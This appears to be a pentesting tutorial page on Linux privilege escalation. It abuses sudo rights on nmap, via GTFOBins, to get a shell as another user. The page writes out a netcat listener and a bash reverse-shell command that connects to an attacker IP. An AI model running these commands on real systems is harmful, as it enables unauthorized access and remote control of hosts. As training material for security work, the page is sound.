---
icon: terminal
---

# Sudo (Nmap) - Linux Privilege Escalation

Use the following command to check whether our user has sudo privileges:

```bash
sudo -l
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/Pasted image 20231119224951.png" alt=""><figcaption></figcaption></figure></div>

If you run with **sudo -u jordan nmap** and it is accepted, this means that no password will be requested, and the command is executed as a jordan user:

<figure><img src="../../.gitbook/assets/Pasted image 20231119225125.png" alt=""><figcaption></figcaption></figure>

Search [GTFOBins](https://gtfobins.github.io/) and filter by **Nmap**:

<figure><img src="../../.gitbook/assets/Pasted image 20231119225156.png" alt=""><figcaption></figcaption></figure>

Finally, if we execute the following command, we will get a shell like Jordan

<figure><img src="../../.gitbook/assets/Pasted image 20231119225402.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/Pasted image 20231119225916.png" alt=""><figcaption></figcaption></figure>

Just like with nmap, when you write, it doesn't appear. What we will do is listen to Netcat from our terminal:

```bash
nc -nlvp 443
```

And in the nmap console, run the following command to get an inverted shell:

```bash
bash -c "bash -i >& /dev/tcp/192.168.71.128/443 0>&1"
```

<figure><img src="../../.gitbook/assets/Pasted image 20231119230952.png" alt="" width="563"><figcaption></figcaption></figure>
